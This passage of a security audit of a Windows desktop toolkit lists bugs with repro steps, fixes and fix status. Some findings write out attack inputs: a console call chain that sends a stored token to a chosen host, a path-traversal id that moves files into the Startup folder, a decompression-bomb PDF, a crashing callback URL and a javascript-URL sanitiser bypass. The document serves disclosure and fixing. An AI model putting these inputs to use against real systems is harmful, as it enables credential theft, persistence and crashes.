- what: None of these use `create_new` or write-to-temp-then-rename, and none check that the output differs from the input. Consequences: (1) `output == input` or a pre-existing name overwrites the user's file (for `join_files` the old file is truncated before it is known the parts can be opened, so a missing part destroys the existing output and leaves a partial file); (2) re-running Extract PDF Images or Split into the same folder replaces earlier results without notice; (3) a crash or full disk leaves a truncated file; (4) `append_file` with `mode: "append"` can add bytes to any existing file, although its comment says "a file this session created".
- repro: Split a file twice into the same folder with a different part size: the second run overwrites `.001…` and leaves stale higher-numbered parts from the first run. Join with `out` = an existing file while one part path is wrong: the old file is truncated and an error is returned.
- fix: Provide one `write_new`/`finish_output` helper: write to `<out>.kit-tmp`, fsync, then `rename` only if the target does not exist (`create_new` for the final name, or ask the UI for a `unique_path`). Reject `output == input` (canonical compare). Track files created by `append_file` in a session set.
- effort: M
- reviewer id: RC-06
- **Status: fixed (6G, Medium round)**, test/notes: Rust fsops tests (`split_refuses_to_replace_earlier_parts`, `atomic_write_replaces_whole_and_cleans_up`, …). Note: `write_file`/`write_text` still replace an existing target atomically on purpose; overwrite protection stays with `unique_path` and the output≠input check

### AUD-022 | Medium | Process cancel can kill an unrelated process (PID reuse), a held pipe hangs a job forever, children outlive Kit

- where: app/src-tauri/src/lib.rs:205-221 (`run_process`), :274-290 (`cancel_process`)
- what: (a) `pids` still holds the PID after `child.wait()` returns, until both `pump` tasks end (`out.await`, `err.await`). If a grandchild (yt-dlp → ffmpeg, an orphaned encoder) keeps stdout open, that window can last indefinitely and the PID may already belong to another process. `cancel_process` then runs `taskkill /T /F /PID` on it and kills the new owner and its tree. (b) The same stuck pipe makes `run_process` never return, so the job stays "running" and no result is delivered. (c) The `child.wait().await.map_err(..)?` early return leaves `pids`, `programs` (blocks engine updates) and `stdins` entries behind. (d) There is no Job Object, so when Kit exits or crashes, ffmpeg/yt-dlp/7z children keep running and writing output (`kill_on_drop` does not run on process exit). (e) `cancel_process` runs `taskkill` synchronously on an async worker.
- repro: Cancel a yt-dlp download whose ffmpeg child outlives the parent, or close Kit during a long ffmpeg encode: ffmpeg keeps running with no UI.
- fix: Remove `pids`/`programs` entries immediately after `child.wait()`; bound the pump joins (e.g. 2 s) and abort them; put children in a Job Object with `JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE` and kill via the job instead of `taskkill`; clean up on every exit path.
- effort: M
- reviewer id: RC-07
- **Status: fixed (6G, Medium round)**, test/notes: Rust `jobobj::tests` (job object kills the tree); the 5 s reader drain timeout is untested

### AUD-023 | Medium | Decompression bomb in a PDF aborts the whole app (Compress / Extract PDF images)

- where: app/src-tauri/src/pdfimg.rs:105 (`stream.decompressed_content()`), :219 and :224 (`tmp.decompressed_content()` / `st.decompressed_content()`)
- what: `decompressed_content()` is the unbounded variant (lopdf 0.48 docs say to use `decompressed_content_with_limit`). The size check `raw.len() < need` happens only after the data was fully inflated. A few-KB FlateDecode stream that expands to many GB exhausts memory, and an allocation failure aborts the process (all running jobs are lost). `Document::load` also has no `LoadOptions::max_decompressed_size`. Width/height come from `as_i64() as u32` (a negative value wraps to a huge number); the `w*h*ncomp` product can wrap in release builds (`overflow-checks` is off) and panics in debug builds.
- repro: Craft a PDF with an image stream `/Width 8000 /Height 8000 /Filter /FlateDecode` whose data inflates to 20+ GB of zeros, then run Compress PDF images. Kit is killed by the out-of-memory abort.
- fix: Use `decompressed_content_with_limit(need)` where `need = w*h*ncomp` is computed with `checked_mul` and capped (for example 512 MB), validate `w`/`h` as positive before casting, and set `LoadOptions::max_decompressed_size`.
- effort: S
- reviewer id: RC-08
- **Status: fixed (6G, Medium round)**, test/notes: Rust `flate_bomb_is_refused_by_the_limit`, `hostile_dimensions_are_rejected_without_overflow`

### AUD-024 | Medium | `read_text` can read past the end of the clipboard buffer (crash)

- where: app/src-tauri/src/clipboard.rs:99-121 (loop at :110)
- what: After `GlobalLock` the code scans for a NUL up to 4,000,000 UTF-16 units, but never limits the scan to `GlobalSize`. Another application may put `CF_UNICODETEXT` data on the clipboard without a terminating NUL (or an odd-size block). The scan then reads beyond the heap block, usually until an access violation, which terminates the whole Kit process (the watcher thread polls every 400 ms with history on). The foreign clipboard is explicitly "outside input".
- repro: A small test program that sets `CF_UNICODETEXT` to a 3-byte `GlobalAlloc` block with no NUL, then Kit with history on. [INFERENCE: not run, based on code.]
- fix: `let units = GlobalSize(h) / 2;` and stop at `min(units, 4_000_000)`.
- effort: S
- reviewer id: RC-09
- **Status: fixed (6G, Medium round)**, test/notes: Rust `clipboard_text_stops_at_nul_or_block_end`

### AUD-025 | Medium | Clipboard images with `BI_BITFIELDS` (common for 32-bit screenshots) are mis-parsed or dropped

- where: app/src-tauri/src/clipboard.rs:213-240 (`dib_to_png`, offset calculation at :220-221)
- what: The synthetic BMP's `bfOffBits` is `14 + header_size + palette`. The compression field (`dib[16..20]`) is never read. For a 40-byte header with `BI_BITFIELDS` (3) or `BI_ALPHABITFIELDS` (6), three or four DWORD colour masks sit between the header and the pixels, so the offset is 12 or 16 bytes too small. The image crate seeks to exactly `bfOffBits` (`bmp/decoder.rs`: `reader.seek(SeekFrom::Start(self.data_offset))`), so pixels are read from the mask bytes: the picture is shifted, or decoding fails on EOF and the copy is silently not recorded in the history.
- repro: Copy a 32-bit BI_BITFIELDS DIB (many screenshot tools, browsers "Copy image"). The history entry is missing, or shows a corrupted image.
- fix: Add the mask bytes (12, or 16 for compression 6) to `offset` when `header_size == 40` and compression is 3 or 6; handle `header_size` 52/56 the same way.
- effort: S
- reviewer id: RC-10
- **Status: fixed (6G, Medium round)**, test/notes: Rust `bitfields_dib_decodes_with_the_masks_skipped`

### AUD-026 | Medium | Hardware-encoder detection caches false negatives for good

- where: app/src-tauri/src/encoders.rs:110-124 (`test_encoder`), :128-147 (`video_encoders`; cache written at :145)
- what: A 12 s timeout, a busy GPU (another encode running), a transient driver error, or a failed ffmpeg start all count as "encoder not available". The result, possibly with no encoders at all, is written to `encoders.json` and trusted until the GPU driver version string changes (`c.driver == driver`). The user then never sees NVENC/QSV/AMF in the UI until they find the force option. The ffmpeg version is not part of the cache key either. The test run is not registered in `Procs`, so an engine switch can happen during it.
- repro: Start the app while a GPU encode or game is saturating the GPU, or while antivirus delays ffmpeg start: the cache says "none" afterwards.
- fix: Distinguish timeout/spawn errors from a clean "unknown encoder" exit; do not cache on those (or cache with a short TTL); add the ffmpeg engine version to the key; serialise concurrent calls.
- effort: S
- reviewer id: RC-11
- **Status: fixed (6G, Medium round)**, test/notes: Rust `only_clear_answers_are_cached`, `cache_key_changes_with_driver_and_ffmpeg`

### AUD-027 | Medium | Folder/file expansion silently skips OneDrive/Dropbox on-demand files and anything deeper than 8 levels, and has no size cap

- where: app/src-tauri/src/lib.rs:300-336 (`is_link_like`, `walk`), :339-350 (`expand_paths`), :424-436 (`file_size`)
- what: `is_link_like` treats every reparse point (`file_attributes & 0x400`) as a link. Cloud placeholders (OneDrive Files On Demand, Dropbox Smart Sync), Windows deduplication and similar are reparse points but not links, so they vanish from drag-and-drop and folder expansion with no message (also a file dropped directly is dropped silently). Depth above 8 returns without a notice, so `file_size` and batch jobs silently under-count. There is no limit on the number of entries, so dropping `C:\` builds a multi-million-entry vector and sends it over IPC. Rust's `file_type().is_symlink()` already covers symlinks and junctions.
- repro: Drop a OneDrive folder with online-only files onto Batch Rename: they are missing. Drop a folder with 12 nested levels: deep files are missing.
- fix: Only skip `IO_REPARSE_TAG_SYMLINK`/`MOUNT_POINT` (that is what `is_symlink()` returns); never skip a path the user dropped explicitly; return a `truncated` flag for depth/count limits.
- effort: S
- reviewer id: RC-12
- **Status: fixed (6G, Medium round)**, test/notes: Rust `expansion_reports_limits_and_never_skips_the_dropped_path`

### AUD-028 | Medium | `unique_path` is check-then-use: two jobs get the same output path (and ffmpeg `-y` overwrites); after 10000 tries it returns an existing file

- where: app/src-tauri/src/lib.rs:488-509 (fallback at :508); app/src/lib/* (37 `"-y"` uses, 48 `uniquePath` calls)
- what: The function only checks `exists()`; nothing reserves the name. Concurrent queue jobs (or the same tool started twice, double-click Start) asking for `result.mp4` receive identical paths and the second ffmpeg `-y` run overwrites the first one's output. The last line returns the first candidate (an existing file) when 2..9999 are all taken. The in-file ignored test `two_callers_never_get_the_same_output_path` documents this.
- repro: Start two conversions of different files with the same base name into the same folder at the same moment.
- fix: Reserve the name atomically: `OpenOptions::new().create_new(true)` an empty placeholder (or keep a process-wide set of handed-out paths), return the placeholder path, and let the writer overwrite its own placeholder.
- effort: M
- also reported as: TL-15
- reviewer id: RC-14
- **Status: fixed (6G, Medium round)**, test/notes: Rust `two_callers_never_get_the_same_output_path` (was ignored), `numbering_continues_past_ten_thousand`

### AUD-029 | Medium | `html_to_pdf` prints browser error pages as if they were the page, shares Kit's WebView2 profile with remote content, and cannot be cancelled

- where: app/src-tauri/src/printpdf.rs:21-73 (builder at :30-40, `on_page_load` at :33-39)
- what: The load signal is `PageLoadEvent::Finished`, which Tauri sends for every finished top-level navigation, including WebView2's own error pages ("Hmm, can't reach this page", 404 pages from the server, certificate errors). The code then prints that page to PDF and reports success, so offline or bad URLs give a "successful" PDF of the error page. [INFERENCE: depends on WebView2 firing `NavigationCompleted` with `IsSuccess=false`; not run.] The hidden window uses the same WebView2 user-data folder as the Kit UI (cookies, cache, service workers of arbitrary sites persist in Kit's profile; not `incognito`). Remote page JS runs for up to 60+15+120 s with no way to stop it, and the output parent folder is not created (WebView2 then fails with a generic error). The IPC check itself is fine: I verified in tauri 2.13.1 (`webview/mod.rs` ~2232) that remote origins without a capability are denied for app commands.
- repro: Turn off Wi-Fi and run Webpage → PDF with `https://example.com`.
- fix: Track `NavigationCompleted.IsSuccess`/HTTP status (via `with_webview` and `add_NavigationCompleted`) and return an error; build the window with `.incognito(true)`; add a cancel hook; `create_dir_all(parent(out))`.
- effort: M
- reviewer id: RC-15
- **Status: PARTLY fixed (6G, Medium round)**, test/notes: Rust: incognito window, load errors / HTTP >= 400 reported instead of printing the error page (compile-checked only, needs a live WebView2). NOT FIXED: cancel hook (needs a new command)

### AUD-030 | Medium | `move_path` can overwrite the destination (`rename` replaces on Windows), clobbers a temp name, and leaves duplicates on partial failure

- where: app/src-tauri/src/fsops.rs:13-38
- what: (a) The "destination does not exist" check is a separate step; `std::fs::rename` on Windows uses `MOVEFILE_REPLACE_EXISTING`, so a file created between the check and the rename is replaced. The `fs::copy` fallback also overwrites. (b) The case-only rename goes through `"{to}.kit-rename-tmp"`, which is renamed over any existing file with that name, and if the second rename fails the user's file stays under the temp name. (c) The copy fallback runs for any rename error on a file (sharing violation, access denied), not just cross-device; if `remove_file(src)` then fails, the copy remains and an error is returned, so a retry says "already exists". (d) Folders on another drive give the raw OS error only.
- repro: Run two Organize Folder moves into the same destination at the same time; or move a file that another program has open to a folder on the same drive.
- fix: Create the destination with `create_new` for the copy path; use `MoveFileExW` without `MOVEFILE_REPLACE_EXISTING` for the rename; take the cross-device path only for `ERROR_NOT_SAME_DEVICE`; use a unique temp name; clean up the copy if the delete fails.
- effort: S
- reviewer id: RC-16
- **Status: fixed (6G, Medium round)**, test/notes: Rust `move_never_replaces_an_existing_destination`, `copy_fallback_refuses_an_existing_destination`

### AUD-031 | Medium | Programs run outside `run_process` are not registered in `Procs.programs`, so engine updates do not wait for them

- where: lib.rs:226-245 (`list_capture_devices`), :259-270 (`run_capture`); exiftool.rs:95-170; encoders.rs:110-124
- what: `busy_with()` in engines.rs only looks at `procs.programs`, which only `run_process` fills. ExifTool runs, ffprobe/ffmpeg `run_capture` calls, capture-device listing and encoder tests can be running while an engine switch happens. The old version folder is kept so impact is small. `run_capture` also has no timeout (a hung ffprobe on a bad network file hangs the command).
- repro: Start a long ExifTool batch and activate a new ExifTool in Settings → Engines.
- fix: Register those processes under a temporary id, and add a timeout to `run_capture`.
- effort: S
- also reported as: RM-06
- reviewer id: RC-22
- **Status: fixed (6G, Medium round)**, test/notes: no unit test (needs running app and engines)

### AUD-032 | Medium | ports guard fails open when the image path cannot be read; elevated taskkill then hits critical processes

- where: app/src-tauri/src/ports.rs:134-139 and 316-330 (guard, image_path), 354-362 (ports_terminate_elevated)
- what: `guard` takes the name from `image_path(pid)` only. `OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION)` or `QueryFullProcessImageNameW` fails for many protected/system-session processes when Kit is not elevated ([INFERENCE]: csrss/wininit/services/smss), or when the path is over 1024 chars. The name is then `""`, so `is_critical` is false. `ports_terminate` fails with "access denied", the UI offers the elevated retry, and `ports_terminate_elevated` runs `taskkill /F` on it. Ending csrss/wininit/services causes a BSOD. The UI list guard uses the toolhelp name and normally hides the button, so this is a backend defence gap (IPC or a stale/forged row). PID reuse is a second gap: the PID is not tied to the name/start time the user saw, so a recycled PID is killed.
- repro: IPC `ports_terminate_elevated` with the PID of csrss.exe from a non-elevated Kit.
- fix: Deny when the name is unknown (fail closed). Also check the toolhelp exe name for the PID, and pass the expected name/creation time from the UI and compare it before killing.
- effort: S
- reviewer id: RS-05
- **Status: fixed (6G, Medium round)**, test/notes: Rust `ports::tests::guard_fails_closed`

### AUD-033 | Medium | startup_set folder items: file name is not validated (path traversal in rename)

- where: app/src-tauri/src/system.rs:2071-2090
- what: `name` is taken from `folder|scope|<name>` and joined to the Startup dir and `KitDisabled`. With `..\x` the rename becomes `from = Startup\..\x` (the parent dir), `to = Startup\KitDisabled\..\x = Startup\x`, so any file in the parent directory (Start Menu\Programs) is moved into the Startup folder, which runs at login. Absolute names replace the base path. Only reachable by a compromised/malicious caller of the IPC (webview), but "move into Startup" is a persistence primitive.
- repro: IPC `startup_set` with id `folder|user|..\evil.lnk`, `on=false`, where `Programs\evil.lnk` exists.
- fix: Require `name` to be a single path component (`Path::new(name).file_name() == Some(name)`, no `\`, `/`, `:`).
- effort: S
- reviewer id: RS-06
- **Status: fixed (6G, Medium round)**, test/notes: Rust `system::tests::startup_names_cannot_escape_the_folder`

### AUD-034 | Medium | explorer_restart: same cmd quoting bug, and `start` may restart a planted explorer.exe

- where: app/src-tauri/src/system.rs:1055-1068
- what: The script contains `start "" explorer.exe`. With std's `\"` escaping cmd fails (simulated: `start \"\"` returns "Access denied" while the first command still ran). So `taskkill /F /IM explorer.exe` runs and Kit's own restart does not; recovery depends on Windows auto-restarting the shell. When it does run, `start` resolves `explorer.exe` relative to the current directory first [INFERENCE]. Also `/F` kills running file copies in Explorer without warning (UI confirmation not checked).
- repro: click "Restart Explorer": taskbar disappears and returns only through the Windows watchdog or not at all.
- fix: Spawn `taskkill.exe` and `%SystemRoot%\explorer.exe` directly with absolute paths, no cmd.
- effort: S
- reviewer id: RS-08
- **Status: fixed (6G, Medium round)**, test/notes: untested (needs a live shell): runs taskkill.exe and explorer.exe by absolute path, no cmd

### AUD-035 | Medium | write_json swallows all errors, so "undoable" state can be silently missing

- where: app/src-tauri/src/system.rs:13-36; callers tweaks_set (:1007-1010), presentation_set (:560-561), mouse_set (:1155-1170)
- what: `write_json` returns `()`; a failed temp write or `MoveFileExW` is ignored. `tweaks_set` then still changes the registry, but no backup exists, so Undo is unavailable. For Presentation Mode, a missing PRES_FILE means a crash leaves icons and notifications off with no recovery, and `presentation_restore` skips restoring values (no file) while still reporting off. When `tweaks_set` fails after the backup was written, the stale backup marks an unchanged tweak as "changed".
- repro: make `%APPDATA%\Kit` read-only, enable Presentation Mode, then switch it off: registry values stay at hidden/muted.
- fix: Return `Result`, abort the system change when the backup/restore file cannot be written, and remove the backup entry when the change fails.
- effort: S
- reviewer id: RS-09
- **Status: fixed (6G, Medium round)**, test/notes: Rust `system::tests::write_json_reports_failure`

### AUD-036 | Medium | Elevated programs are started by bare name through ShellExecute (search-path planting)

- where: system.rs:70-107 (run_elevated); callers envvars.rs (`reg.exe`), hostsfile.rs (`cmd.exe`), ports.rs:354 (`taskkill.exe`)
- what: `lpFile` is `reg.exe`/`cmd.exe`/`taskkill.exe` without a path and no `lpDirectory`. ShellExecute searches the current directory before the system directory [INFERENCE]; a planted exe in Kit's working directory (e.g. a downloads folder when launched via file association) would be run elevated after the user approves a generic UAC prompt. `run_elevated` also waits with INFINITE, leaving a blocking thread forever if the helper hangs.
- fix: Use absolute `%SystemRoot%\System32\...` paths. Use a finite wait.
- effort: S
- reviewer id: RS-10
- **Status: fixed (6G, Medium round)**, test/notes: Rust `system::tests::elevated_programs_get_absolute_system_paths`

### AUD-037 | Medium | Flaky/colliding registry self-tests

- where: system.rs:2156-2172 (`reg_roundtrip_hkcu`), envvars.rs tests (`write_backup_restore_on_selftest_key`)
- what: The system test uses and finally `delete_tree`s `Software\Kit\SelfTest`; the env test uses `Software\Kit\SelfTest\EnvTest` (a subkey). Cargo runs tests in parallel threads, so the system test can delete the env test's tree mid-run, failing its asserts at random.
- fix: Use unique roots (e.g. `SelfTest\Reg-<pid>`) per test.
- effort: S
- reviewer id: RS-11
- **Status: fixed (6G, Medium round)**, test/notes: self-tests use per-process registry keys; flakiness was timing-dependent, a clean run does not prove it gone

### AUD-038 | Medium | Spectrogram/Waveform decode reports success for a truncated or failed decode

- where: app/src-tauri/src/audioviz.rs:~418-436 (`Err(_) => break` on pipe read), :~447-465 (`code` and `stderr` used only when `frames == 0`)
- what: If ffmpeg hits an error mid-file (corrupt/truncated stream, I/O error on a network/USB source) it exits non-zero after emitting part of the PCM. The reader loop sees EOF (or a read error, which is also treated as EOF), `s.done = true` and the session opens normally with `frames > 0`. Exit code and stderr are discarded. The user then analyses peak, RMS, clipping, loudness and selections of only the decoded prefix and is not told. This tool exists to report such measurements.
- repro: Open an MP3/WAV truncated mid-frame, or a large file from a disconnected drive. The tool opens normally and shows a shorter file with no warning.
- fix: Keep `code` and the last stderr lines; when `code != 0` and `frames > 0`, return them in `OpenInfo` (e.g. `warning`) and show a banner. Treat `Err(_)` from `read` as an error, not EOF.
- effort: S
- reviewer id: RM-04
- **Status: fixed (6G, Medium round)**, test/notes: Rust `partial_decode_is_reported`

### AUD-039 | Medium | Concurrent installs of the same engine race on the shared version folder and cancel token

- where: engines.rs:`engine_install` (pre-check at the `dest.join(".tested")` test, then `remove_dir_all(&dest)` on both success path and the `res.is_err()` path), `Engines::token/done` (`install:<id>` key); src/lib/engines.svelte.ts:`downloadEngineNow` (does not set `eng.installing[id]`), :`installEngine` (does)
- what: The already-installed check and the later rename into `dest` are not atomic and there is no per-engine lock. The first-use dialog (`downloadEngineNow`) and the background auto-updater (`installEngine`) can run for the same engine at once. Both pass the pre-check. One then `remove_dir_all(&dest)` and renames over a folder the other already finished or even **activated**; if the loser fails, the error path deletes `dest` (the other's finished or active version). The second `token()` replaces the first in the map, so `engine_cancel` only reaches the latest install and the first one's `done()` removes the other's token. The work folder name has millisecond resolution, so two starts in the same ms share a folder.
- repro: With yt-dlp missing, open Download Video (dialog, "Download") while the auto-updater runs its first check. Cancel or fail one of them. The other's `engines\yt-dlp\<ver>` can be removed under it.
- fix: A per-engine `Mutex`/in-flight set in `Engines`: reject a second `engine_install` with "already running". Create `dest` only via atomic rename; on failure delete only what this call created. Use a unique work dir (pid + counter).
- effort: S
- reviewer id: RM-05
- **Status: fixed (6G, Medium round)**, test/notes: Rust `one_install_per_engine`; install flow itself not run

### AUD-040 | Medium | Storage scan: 2M-record cap drops whole directories nondeterministically and understates totals; very large memory use

- where: storage.rs:21 (`MAX_RECORDS`), :172-178 (cap check), :119-125/:139-144 (`NodeRec` holds a full path `String` per node)
- what: Each record stores `name` plus the full path string, which is roughly 150–250 B per node. At the 2,000,000 limit that is 400 MB or more held in the `Mutex<Vec>`, then cloned again into `StorageNode`s. When `base + n > MAX_RECORDS`, the **entire directory listing** is discarded, with only `errors += 1`. Which directories are lost depends on thread scheduling, so repeated scans of the same drive give different totals. `total_bytes`/`file_count` are silently low, with no "limit reached" flag. A system drive with more than 2M files is common.
- repro: Scan `C:\` on a machine with more than 2M files, twice. Totals differ and fall short of the real usage.
- fix: Store `(name, parent)` only and rebuild paths lazily (or in `build_tree`). On reaching the cap, keep counting sizes without storing nodes (aggregate into the parent) and return `truncated: true`.
- effort: M
- reviewer id: RM-07
- **Status: fixed (6G, Medium round)**, test/notes: Rust `record_limit_keeps_totals_complete_and_flags_truncation`, `paths_are_rebuilt_from_names`; memory use not measured

### AUD-041 | Medium | Stale-PCM sweep can delete another running Kit instance's live temp file

- where: audioviz.rs:`sweep_stale` + `audioviz_open` (called under SESSIONS lock for every open); no single-instance guard found in src-tauri (no `single_instance` in Cargo.toml/lib.rs)
- what: All instances share `%TEMP%\kit-tools\kit-audioviz-<id>.pcm`. `sweep_stale` deletes every such file whose id is not in *this process's* SESSIONS. Opening a file in instance B removes instance A's live PCM. Rust opens files with FILE_SHARE_DELETE, so the unlink succeeds. A's waveform zoom, spectrogram frames, selection stats and playback then fail with "Could not read the decoded audio". Ids are `v<Date.now base36><seq>` per instance, so two instances starting in the same ms also truncate each other's file via `File::create`.
- repro: Start Kit twice, open an audio file in each tool window, open another in the second. The first window's views break.
- fix: Put the process id in the file name (`kit-audioviz-<pid>-<id>.pcm`) and sweep only files whose pid is dead, or a lock file per file.
- effort: S
- reviewer id: RM-08
- **Status: fixed (6G, Medium round)**, test/notes: Rust `sweep_leaves_files_of_running_instances`, `pcm_names_carry_the_owner_pid`

### AUD-042 | Medium | Decoded PCM temp file has no size/free-space limit

- where: audioviz.rs:`audioviz_open`/`decode` (`File::create(pcm)` in `%TEMP%`, rate up to 96 kHz, stereo, 16-bit)
- what: The temp file grows with the decoded duration at up to about 384 KB/s. A multi-hour recording or a malformed container claiming a very long stream writes tens of GB to the system drive (`%TEMP%`) before "disk full" stops it. Nothing checks free space or duration first. The only guard is the write error after the disk is full, which can break the rest of the system. The file also stays on disk (unencrypted copy of the user's audio) until tool exit.
- repro: Open a 24 h (or synthetic very long) audio file at 96 kHz stereo.
- fix: Before decoding compare probed duration × bytes/s against free space on the temp drive, cap frames (e.g. refuse above a configurable limit), or lower the rate.
- effort: S
- reviewer id: RM-09
- **Status: fixed (6G, Medium round)**, test/notes: Rust `pcm_limits`

### AUD-043 | Medium | Old "pending" engine versions are never pruned and can make the installer fail with "already installed"

- where: engines.rs:`engine_list` (`pending` = first `.tested` dir that is not active/previous, `read_dir` order), `engine_install` (pre-check `dest.join(".tested").exists()`), `engine_activate` (only deletes the old *previous*); src/lib/engines.svelte.ts:`installEngine` (`r.pending === l.version` decides whether to skip install)
- what: Clicking "Switch later" or an app exit while waiting for an idle moment leaves a tested but inactive version on disk (100–200 MB for FFmpeg). If a newer version is installed later, the old one is never deleted. With two `.tested` versions, `engine_list` reports whichever `read_dir` returns first. If that is the older one, the UI sees `pending !== latest`, calls `engine_install` for the newest and gets "already installed", so the update keeps failing until the folder is removed manually.
- repro: Update FFmpeg v1, choose "Switch later". Release v2 appears; install v2 while a job runs (it stays pending too). Restart Kit. `pending` may report v1, and install of v2 errors "ffmpeg v2 is already installed."
- fix: On a successful `engine_install` delete every other non-active, non-previous version of that engine. Make `pending` deterministic (highest/ newest), or return all pendings. Make `engine_install` of an already tested identical version return success.
- effort: S
- reviewer id: RM-10
- **Status: fixed (6G, Medium round)**, test/notes: Rust `pending_is_deterministic_and_newest`, `install_prunes_superseded_versions`

### AUD-044 | Medium | `"csp": null`: any script injected into the main webview gets Kit's whole command surface

- where: app/src-tauri/tauri.conf.json:25-27; app/src-tauri/src/lib.rs (about 100 `#[tauri::command]`s, with no `AppManifest`/`build.rs` command ACL; `build.rs` is `tauri_build::build()`)
- what: There is no CSP, and custom commands are unrestricted for local windows. Tauri only blocks remote origins. Commands such as `write_file`, `remove_file`, `run_process`, `read_file` and `ai_exec` are all callable by any JS that runs in the local webview.
  - Today I found few HTML sinks: `{@html}` in QrTool/WifiTool use locally generated SVG, and `markdownToHtml` output is only loaded in the print window.
  - But the permission model is "one XSS equals code execution as the user".
  - `markdownToHtml` (`docs.ts:77-83`) uses a weak sanitiser. The `^\s*javascript:` regex misses `java&#9;script:`, and `style` attributes are not stripped. It is only a defence-in-depth problem while the output is loaded in an IPC-less print window.
- repro: Not triggerable today without a sink. It becomes exploitable with any future `{@html}`/DOM injection (a filename, an AI/OCR result, a tag value).
- fix: Set a strict CSP. For example: `default-src 'self'; script-src 'self' 'wasm-unsafe-eval'; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob:; font-src 'self' data:; worker-src 'self' blob:; connect-src ipc: http://ipc.localhost`. Test every tool (workers, wasm, pdf.js). Add an `AppManifest` command list or capability scoping for the IPC surface the pixel window needs.
- effort: M
- also reported as: TS-14, RC-13
- reviewer id: RN-03
- **Status: fixed (6G, Medium round)**, test/notes: mcpnet.test.ts (policy shape); NOT verified in the running app by the author, see the verification note in the 6G release notes. The per-command AppManifest ACL was not added

### AUD-045 | Medium | Stored credentials are not bound to a host. Webview code can add an attacker server and send any secret to it

- where: app/src-tauri/src/ai.rs:54-56 (`ai_set_servers`), :85-95 (`allowed`), :361-420 (`ai_http` `KeyHeader`), :427-475 (`ai_oauth_post` `secret_from`), :109-131 (`cred_read`), :192-209 (`ai_key_has`/`ai_key_hint`)
- what: The "secrets never reach the webview" design is enforced only by convention.
  - `ai_set_servers(hosts)` lets the caller extend the allow-list at will.
  - `ai_http`/`ai_form`/`ai_fetch_file` accept any credential name plus any header name and prefix. Names like `mcp-http-token` and the OAuth access/refresh keys are valid.
  - So code running in the webview (see RN-03) can call `ai_set_servers(["evil.example"])`, then `ai_http(url="https://evil.example/", key={key:"mcp-http-token",header:"X",prefix:""})`. This exfiltrates the MCP token or any API key and its OAuth tokens.
  - `ai_key_hint` also leaks the last 4 characters of any credential, including the MCP token.
- repro: In the dev console of a debug build: `await invoke("ai_set_servers",{hosts:["127.0.0.1:9"]}); await invoke("ai_http",{id:"x",method:"POST",url:"http://127.0.0.1:9/",headers:[],body:"",key:{key:"mcp-http-token",header:"X-T",prefix:""},stream:false,timeoutMs:1000})`. A listener on port 9 receives the token.
- fix: Bind each credential name to an allowed host set in Rust (for example `openai` → api.openai.com, `deepl` → api(-free).deepl.com), and keep `mcp-http-token` out of `ai_*` entirely. Ignore `ai_set_servers` for credentials unless the user confirmed the pair in a native dialog. Restrict `ai_key_hint` to known names.
- effort: M
- reviewer id: RN-04
- **Status: fixed (6G, Medium round)**, test/notes: Rust `ai::tests` (credential names and host binding), ainet.test.ts. Behaviour change: pointing the LLM server at a new address makes its saved key unusable until re-entered

### AUD-046 | Medium | `pct_decode` panics on a multi-byte character after `%`, and the OAuth wait then hangs

- where: app/src-tauri/src/oauth.rs:71-91 (slice at :77); caller `wait_callback` :146 (`query(q)` runs before the `state` check)
- what: `s[i + 1..i + 3]` slices bytes of a `&str`. For `%aé` (or any `%` followed by a char whose UTF-8 boundary falls inside those two bytes) this is not a char boundary, so it panics.
  - The decode runs before `state` is compared, so any process or web page that can reach the random loopback port can crash the sign-in with `GET /callback?x=%aé`.
  - The panic kills the `oauth_wait` task. The invoke promise never resolves, so the UI stays on "waiting" forever. The `Slot` stays in the map.
  - The repo already carries an `#[ignore]`d test that documents it (`decoding_never_panics_on_multibyte_text`).
- repro: Start any browser sign-in, then `curl "http://127.0.0.1:<port>/callback?x=%aé"`.
- fix: Decode on bytes (`b[i+1..i+3]` into `from_utf8`/`hex_val`) or use `str::get(i+1..i+3)`. Un-ignore the test. Also add `.catch` handling or a timeout in the frontend wait.
- effort: S
- reviewer id: RN-05
- **Status: fixed (6G, Medium round)**, test/notes: Rust `oauth::tests` (was ignored, now passing)

### AUD-047 | Medium | `mcp_list_files` can loop forever on a junction cycle and returns duplicates

- where: app/src-tauri/src/mcp.rs:131-155
- what: Directories are queued by their canonical path (`stack.push(c.path)`) with no visited set. A junction/symlink inside an allowed folder that points to an ancestor or sibling (`A\loop -> A`) re-queues `A` endlessly. When the folder contains no files the loop never ends and never reaches `limit`, so the command thread spins at 100% CPU and the tool call never answers. With files, the same files are returned up to `limit` times. The command is also synchronous and does `canonicalize` of every allowed folder for every directory entry (O(entries × allowed)).
- repro: `mklink /J C:\allowed\a\loop C:\allowed\a` with `a` empty, then call any file tool with `files: ["C:\\allowed\\a"]`.
- fix: Keep a `HashSet` of visited canonical directories. Canonicalise the allowed list once. Run the walk with a time or entry cap and a cancel signal.
- effort: S
- reviewer id: RN-09
- **Status: fixed (6G, Medium round)**, test/notes: Rust `listing_survives_a_junction_cycle`

### AUD-048 | Medium | Folders with more than 2000 entries are silently truncated before the extension filter, so the agent gets partial results without notice

- where: app/src/lib/mcp/server.ts:312; app/src-tauri/src/mcp.rs:131-155
- what: `listFiles(dir, 2000)` returns the first 2000 files of any type (DFS order, unsorted once the limit is hit). `wanted()` is applied afterwards, and the "more than 2000 files" error never triggers because the list is already capped. A folder with 5000 mixed files processes an arbitrary subset of the matching ones and reports success.
- repro: Folder with 3000 `.txt` and 100 `.jpg`. Call an image tool with `files:[folder]`. Only the jpgs among the first 2000 entries are processed, and the result says "done".
- fix: Filter by accepted extension inside the walk. When the limit is exceeded return an explicit "truncated" signal and fail the call (the server already has the message text for that case).
- effort: S
- reviewer id: RN-10
- **Status: fixed (6G, Medium round)**, test/notes: Rust `listing_filters_inside_the_walk_and_reports_truncation`, mcp.test.ts

### AUD-049 | Medium | Restarting the MCP server races with itself: concurrent `mcp_start`, or start right after stop, can leave both transports dead

- where: app/src-tauri/src/mcp.rs:204-225 (`mcp_start`), :353-380 (`pipe::serve`); app/src/components/SettingsMcp.svelte:25-48 and app/src/lib/mcp/runtime.svelte.ts `applyMcp` (no serialisation)
- what: Two ways to fail.
  1. `mcp_start` calls `mcp_stop` and then immediately creates the pipe with `first_pipe_instance(true)`. The old accept task and old connection tasks only notice `stop` asynchronously, so their pipe instances still exist. The creation fails ("Another program may already use the name"), and the same happens with the HTTP port (`AddrInUse`) when the port is re-bound.
